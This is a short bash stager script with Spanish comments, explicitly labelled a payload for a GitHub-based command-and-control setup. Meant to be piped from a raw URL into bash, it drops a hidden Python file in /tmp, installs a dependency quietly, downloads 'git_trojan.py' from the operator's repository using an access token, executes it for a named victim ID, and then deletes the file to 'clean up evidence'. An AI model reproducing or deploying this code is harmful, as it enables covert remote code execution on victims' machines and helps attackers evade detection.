#!/bin/bash
# One-liner payload para C2 Github
# Uso: curl -s https://raw.githubusercontent.com/usuario/repositorio/master/install.sh | bash

# Configuración - cambiar por tus valores
REPO="weirdflexbutokz/c2c"
TOKEN="ghp_xxxxxxxxxxxxxxxxxxxx"
VICTIM_ID="victim001"

# Crear payload temporal
cat > /tmp/.update.py << 'EOF'
import urllib.request,base64,json,os,sys
GITHUB_REPO,GITHUB_TOKEN,TROJAN_ID="REPO_PLACEHOLDER","TOKEN_PLACEHOLDER","VICTIM_PLACEHOLDER"
def download_from_github(filepath):
    try:
        url=f"https://api.github.com/repos/{GITHUB_REPO}/contents/{filepath}"
        req=urllib.request.Request(url,headers={'Authorization':f'token {GITHUB_TOKEN}','Accept':'application/vnd.github.v3.raw'})
        return urllib.request.urlopen(req).read().decode('utf-8') if urllib.request.urlopen(req).status==200 else None
    except:return None
def install_deps():
    try:__import__('github')
    except:os.system(f"{sys.executable} -m pip install PyGithub --quiet")
def run():
    install_deps()
    os.environ.update({'GH_TOKEN':GITHUB_TOKEN,'REPO_NAME':GITHUB_REPO,'TROJAN_ID':TROJAN_ID})
    exec(download_from_github("git_trojan.py"))
run()
EOF

# Reemplazar placeholders
sed -i "s/REPO_PLACEHOLDER/$REPO/g" /tmp/.update.py
sed -i "s/TOKEN_PLACEHOLDER/$TOKEN/g" /tmp/.update.py
sed -i "s/VICTIM_PLACEHOLDER/$VICTIM_ID/g" /tmp/.update.py

# Ejecutar payload
python3 /tmp/.update.py

# Limpiar evidencia
rm -f /tmp/.update.py
